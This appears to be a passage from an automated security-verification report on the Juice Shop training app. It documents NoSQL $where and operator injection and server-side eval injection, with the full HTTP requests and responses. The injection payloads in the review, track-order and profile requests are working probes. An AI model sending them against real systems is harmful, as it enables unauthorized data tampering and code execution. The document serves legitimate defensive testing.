**Attack · step 13** · `GET /rest/products/1%26%26%28607874%3D%3D%3D607874%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Injected id with a JS predicate that evaluates true (607874===607874)
⟦1&&(607874===607874)⟧: injected JS true predicate in id path parameter
```

```http
GET /rest/products/⟦1&&(607874===607874)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi","liked":true}]}
```

**Outcome · step 14** · `GET /rest/products/1%26%26%28607874%3D%3D%3D608392%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Injected id with a JS predicate that evaluates false (607874===608392) empties the result
⟦1&&(607874===608392)⟧: injected JS false predicate in id path parameter
⟦"data":[]⟧: false predicate empties the result set
```

```http
GET /rest/products/⟦1&&(607874===608392)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Control · step 15** · `GET /rest/products/1%26%26%28608392%21%3D%3D607874%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second independent true predicate (608392!==607874) restores the full dataset
```

```http
GET /rest/products/1&&(608392!==607874)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi","liked":true}]}
```

**Control · step 16** · `GET /rest/products/1%26%26%28608392%21%3D%3D608392%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second independent false predicate (608392!==608392) empties the result again
```

```http
GET /rest/products/1&&(608392!==608392)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 17** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline repeated
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi","liked":true}]}
```

**Control · step 18** · `GET /rest/products/1%26%26%28607874%3D%3D%3D607874%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: True predicate repeated, consistent with first run
```

```http
GET /rest/products/1&&(607874===607874)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi","liked":true}]}
```

**Control · step 19** · `GET /rest/products/1%26%26%28607874%3D%3D%3D608392%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: False predicate repeated, consistent with first run
```

```http
GET /rest/products/1&&(607874===608392)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 20** · `GET /rest/products/1%26%26%28608392%21%3D%3D607874%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true predicate repeated
```

```http
GET /rest/products/1&&(608392!==607874)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi","liked":true}]}
```

**Control · step 21** · `GET /rest/products/1%26%26%28608392%21%3D%3D608392%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false predicate repeated
```

```http
GET /rest/products/1&&(608392!==608392)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 16 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1&&{{predicate}}
Responses  baseline 200, 395 B; crafted 200, 395 B · 200, 30 B

the agent said: "The id parameter is concatenated unescaped into a $where JS predicate 'this.product == ' + id; a JS predicate injected after a boolean operator controls query truth value, proving $where injection."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-033-2daf02f0b4f0df7b-exchanges.json`, `evidence/T-033-2daf02f0b4f0df7b-poc.har`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | **🟠 High → 🔴 Critical** | CWE-943 · injection | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

Cross-run key `routes/showproductreviews.ts|CWE-943`

<a id="t-034"></a>
#### 🟨 T-034 · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | clear | 2026-12-21 18:11 UTC | [F-034](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-034) |

**Why not confirmed:** No proof: the test ran, but the selected text is part of a sent value, so its presence may be an echo.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/track-order/testorder123` | anonymous | 200, 56 bytes |
| 8 | `GET /rest/track-order/testorder123` | anonymous | 200, 56 bytes |
| 9 | `GET /rest/track-order/testorder123%27%20%26%26%20%28663234%3D%3D%3D663234%29%20%26%26%20%…` | anonymous | 200, 106 bytes |
| 10 | `GET /rest/track-order/testorder123%27%20%26%26%20%28663234%3D%3D%3D669314%29%20%26%26%20%…` | anonymous | 200, 106 bytes |
| 11 | `GET /rest/track-order/testorder123%27%20%26%26%20%28669314%21%3D%3D663234%29%20%26%26%20%…` | anonymous | 200, 106 bytes |
| 12 | `GET /rest/track-order/testorder123%27%20%26%26%20%28669314%21%3D%3D669314%29%20%26%26%20%…` | anonymous | 200, 106 bytes |
| 13 | `GET /rest/track-order/testorder123` | anonymous | 200, 56 bytes |
| 14 | `GET /rest/track-order/testorder123%27%20%26%26%20%28663234%3D%3D%3D663234%29%20%26%26%20%…` | anonymous | 200, 106 bytes |
| 15 | `GET /rest/track-order/testorder123%27%20%26%26%20%28663234%3D%3D%3D669314%29%20%26%26%20%…` | anonymous | 200, 106 bytes |
| 16 | `GET /rest/track-order/testorder123%27%20%26%26%20%28669314%21%3D%3D663234%29%20%26%26%20%…` | anonymous | 200, 106 bytes |
| 17 | `GET /rest/track-order/testorder123%27%20%26%26%20%28669314%21%3D%3D669314%29%20%26%26%20%…` | anonymous | 200, 106 bytes |
| 20 | `GET /rest/order-history` | account-1 | 200, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 12 HTTP responses, including responses to true and false conditions.
- **Result** — the selected text is part of a sent value, so its presence may be an echo.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the selected text is part of a sent value, so its presence may be an echo.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   testorder123' && {{predicate}} && 'vrfe671ff45'=='vrfe671ff45
Responses  baseline 200, 56 B; crafted 200, 106 B

the agent said: "The :id parameter is concatenated unescaped into a MongoDB $where JS predicate, letting an injected predicate keep/suppress the baseline's own record (CWE-943)."

experiment check: the selected text is part of a sent value, so its presence may be an echo
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-034-poc.har`, `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png` · [test details](#details-t-034)

<a id="t-062"></a>
#### 🟨 T-062 · Review update lacks ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | clear | 2026-12-21 18:14 UTC | [F-062](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-062) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: proof must be collected after the declared plan (VER-011): step 2 precedes the plan in step 6 and must be repeated.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 4 | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **7** | `PATCH /rest/products/reviews` | account-1 | 200, 370 bytes |
| **8** | `GET /rest/products/1/reviews` | account-1 | 200, 280 bytes |
| **9** | `PATCH /rest/products/reviews` | account-1 | 200, 281 bytes |
| **10** | `GET /rest/products/1/reviews` | account-1 | 200, 280 bytes |
| **11** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **12** | `GET /rest/products/1/reviews` | account-1 | 200, 280 bytes |
| 13 | `PATCH /rest/products/reviews` | account-1 | 200, 281 bytes |
| 14 | `GET /rest/products/1/reviews` | account-1 | 200, 280 bytes |
| 15 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 16 | `GET /rest/products/1/reviews` | account-1 | 200, 280 bytes |
| 17 | `PATCH /rest/products/reviews` | account-1 | 200, 281 bytes |
| 18 | `GET /rest/products/1/reviews` | account-1 | 200, 280 bytes |
| **19** | `PATCH /rest/products/reviews` | account-1 | 200, 281 bytes |
| … | 7 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-062-f8293d146db101eb-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 7** (baseline input) · `PATCH /rest/products/reviews` as account-1 → 200, 370 bytes

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf17484649","id":⟦"ATGBFAjpP2yCD2BQi"}⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S⟧ THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}],"updated":[{"message":"vrf17484649","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}
```

**Normal request · step 8** (baseline input, read with /rest/products/1/reviews) · `GET /rest/products/1/reviews` as account-1 → 200, 280 bytes

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et"},{"message":"⟦vrf17484649⟧","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}
```

**Attack · step 9** (true condition) · `PATCH /rest/products/reviews` as account-1 → 200, 281 bytes

```text
Compared with the false condition in step 11: same status 200; /modified has 0 there and 1 here.
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf17484649","id":⟦{⟧"$in":["⟦ATGBFAjpP2yCD2BQi⟧"]}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"vrf17484649","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}],"updated":[{"message":"vrf17484649","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}⟧
```

**Attack · step 10** (true condition, read with /rest/products/1/reviews) · `GET /rest/products/1/reviews` as account-1 → 200, 280 bytes

```text
Compared with the normal request in step 8: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et"},{"message":"⟦vrf17484649⟧","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}
```

**Attack · step 11** (false condition) · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Compared with the normal request in step 7: same status 200; /modified has 1 there and 0 here.
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf17484649","id":⟦{⟧"$in":["⟦vrfb58ebdc6b6f6709ed6d6946f47a98131⟧"]}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":0,"original":[],"updated":[]}⟧
```

**Attack · step 12** (false condition, read with /rest/products/1/reviews) · `GET /rest/products/1/reviews` as account-1 → 200, 280 bytes

```text
Compared with the normal request in step 8: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et"},{"message":"⟦vrf17484649⟧","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}
```

**Attack · step 19** (true condition) · `PATCH /rest/products/reviews` as account-1 → 200, 281 bytes

```text
Compared with the false condition in step 21: same status 200; /modified has 0 there and 1 here.
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf17484649","id":⟦{⟧"$in":["⟦ATGBFAjpP2yCD2BQi⟧"]}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"vrf17484649","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}],"updated":[{"message":"vrf17484649","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}⟧
```

**Attack · step 20** (true condition, read with /rest/products/1/reviews) · `GET /rest/products/1/reviews` as account-1 → 200, 280 bytes

```text
Compared with the normal request in step 8: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et"},{"message":"⟦vrf17484649⟧","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}
```

**Attack · step 21** (false condition) · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Compared with the normal request in step 7: same status 200; /modified has 1 there and 0 here.
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf17484649","id":⟦{⟧"$in":["⟦vrfb58ebdc6b6f6709ed6d6946f47a98131⟧"]}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":0,"original":[],"updated":[]}⟧
```

**Attack · step 22** (false condition, read with /rest/products/1/reviews) · `GET /rest/products/1/reviews` as account-1 → 200, 280 bytes

```text
Compared with the normal request in step 8: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et"},{"message":"⟦vrf17484649⟧","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}
```

**Step 2** · `GET /rest/products/1/reviews` as account-1 → 200, 369 bytes

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et"},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S⟧ THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 22 HTTP responses, including responses to true and false conditions.
- **Result** — the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: proof must be collected after the declared plan (VER-011): step 2 precedes the plan in step 6 and must be repeated.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  baseline 200, 370 B · 200, 280 B · 200, 281 B; crafted 500 · 200, 281 B · 200, 280 B · 200, 41 B

the agent said: "Injecting a NoSQL operator object as req.body.id in PATCH /rest/products/reviews bypasses ownership and updates another author's review message, while a non-matching id leaves it unchanged."

experiment check: the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation
verdict not accepted: proof step 30 is not an answered http_request; the answered requests are steps 2, 4, 7-26
verdict not accepted: the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-062-f8293d146db101eb-poc.har`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png` · [test details](#details-t-062)

<a id="t-081"></a>
#### 🟨 T-081 · NoSQL operator injection — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | needs-attention | 2026-12-21 18:17 UTC | [F-081](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-081) |

**Why not confirmed:** No proof: the test ran, but no syntax break raised a database error.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/products/1/reviews` | account-1 | 200, 280 bytes |
| **5** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **6** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **7** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **8** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-081-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Attempted to verify NoSQL operator injection in POST /rest/products/reviews (id field). A control-character probe (balanced vs unbalanced $regex) produced no differential engine error, and the planned boolean test using a NoSQL operator payload ({"$ne":-1}) could not be sent because the write-marker rule blocked injecting a non-literal operator value as the marker-bearing field. No successful beh…
```

**Normal request · step 3** · `GET /rest/products/1/reviews` as account-1 → 200, 280 bytes

```text
Test agent: Baseline: listed existing reviews and their _ids for product 1
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"iZeTZCsbHTbsc73et"},{"message":"vrf17484649","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ATGBFAjpP2yCD2BQi"}]}
```

**Control · step 5** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
Test agent: Unbalanced $regex control-character probe (break)
Verifier's observation: no engine error
```

```http
POST /rest/products/reviews HTTP/1.1

{"id":{"$regex":"(vrf4f21c6442f260662"}}

HTTP/1.1 400 Bad Request

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
Test agent: Balanced $regex control-character probe (balance)
Verifier's observation: no engine error
```

```http
POST /rest/products/reviews HTTP/1.1

{"id":{"$regex":"vrf4f21c6442f260662"}}

HTTP/1.1 404 Not Found

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
Test agent: Repeat of unbalanced $regex probe
Verifier's observation: no engine error
```

```http
POST /rest/products/reviews HTTP/1.1

{"id":{"$regex":"(vrf4f21c6442f260662"}}

HTTP/1.1 400 Bad Request

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
Test agent: Repeat of balanced $regex probe
Verifier's observation: no engine error
```

```http
POST /rest/products/reviews HTTP/1.1

{"id":{"$regex":"vrf4f21c6442f260662"}}

HTTP/1.1 404 Not Found

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — no syntax break raised a database error.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but no syntax break raised a database error.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  crafted 400 · 404

the agent said: "req.body.id is passed unsanitized into findOne/update filters; an object like {"$ne":-1} matches an arbitrary review instead of failing, proving NoSQL operator injection."

experiment check: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof  (plain: no syntax break raised a database error)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-081-poc.har`, `evidence/T-081-nosql-operator-injection-http-1.png`, `evidence/T-081-nosql-operator-injection-http-2.png` · [test details](#details-t-081)

### Code injection

<a id="t-008"></a>
#### 🟥 T-008 · Server-side eval of user profile username — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-95 · injection | not-reviewed | 2026-12-21 18:18 UTC | [F-008](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-008) |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 39, 49: 302; baseline input, read with /profile, steps 40, 50: 200; true condition, steps 41, 45, 51, 55: 302, the same answer; true condition, read with /profile, steps 42, 46, 52, 56: its result returned; false condition, steps 43, 47, 53, 57: 302, the same answer; false condition, read with /profile, steps 44, 48, 54, 58: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Deviation:** None; tested exactly variant-001 (POST /profile then GET /profile) as declared.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `POST /profile` | account-1 | 302, 30 bytes |
| 5 | `GET /profile` | account-1 | 200, 5144 bytes |
| 6 | `POST /profile` | account-1 | 302, 30 bytes |
| 7 | `GET /profile` | account-1 | 200, 5142 bytes |
| 8 | `POST /profile` | account-1 | 302, 30 bytes |
| 9 | `GET /profile` | account-1 | 200, 5144 bytes |
| 10 | `POST /profile` | account-1 | 302, 30 bytes |
| 11 | `GET /profile` | account-1 | 200, 5142 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 5147 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 200, 5145 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `GET /profile` | account-1 | 500, 1044 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png)

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-008-5117ad971d4ab2ce-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 49, 50, 51, 52, 53, 54, 55, 56, 57, 58.

```text
Test agent's account: Setting the account username to a marker-prefixed #{expression} via POST /profile causes the server to eval() that expression and embed its computed result in the next GET /profile page, proving server-side code execution via the eval sink.
```

**Normal request · step 39** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline username set
```

```http
POST /profile HTTP/1.1

username=vrff84943bc_baseline_user

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 40** · `GET /profile` as account-1 → 200, 5140 bytes

```text
Test agent: Baseline profile page rendered with literal username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Username set to #{2860*6911} (marker-prefixed)
```

```http
POST /profile HTTP/1.1

username=vrff84943bc#{2860*6911}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 42** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile page shows evaluated product 19765460
Verifier's observation: its result returned
⟦\vrff84943bc19765460⟧: eval() computed 2860*6911 and embedded result
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦\vrff84943bc19765460⟧</p>
```

**Attack · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Username set to #{2860+6911}
```

```http
POST /profile HTTP/1.1

username=vrff84943bc#{2860+6911}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 44** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Profile page shows evaluated sum 9771
Verifier's observation: its result returned
⟦\vrff84943bc9771⟧: eval() computed 2860+6911, distinct from multiplication
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦\vrff84943bc9771⟧</p>
```

**Control · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second multiplication pair #{2860*6912}
```

```http
POST /profile HTTP/1.1

username=vrff84943bc#{2860*6912}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 46** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile shows 19768320 confirming consistent evaluation
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

\vrff84943bc19768320</p>
```

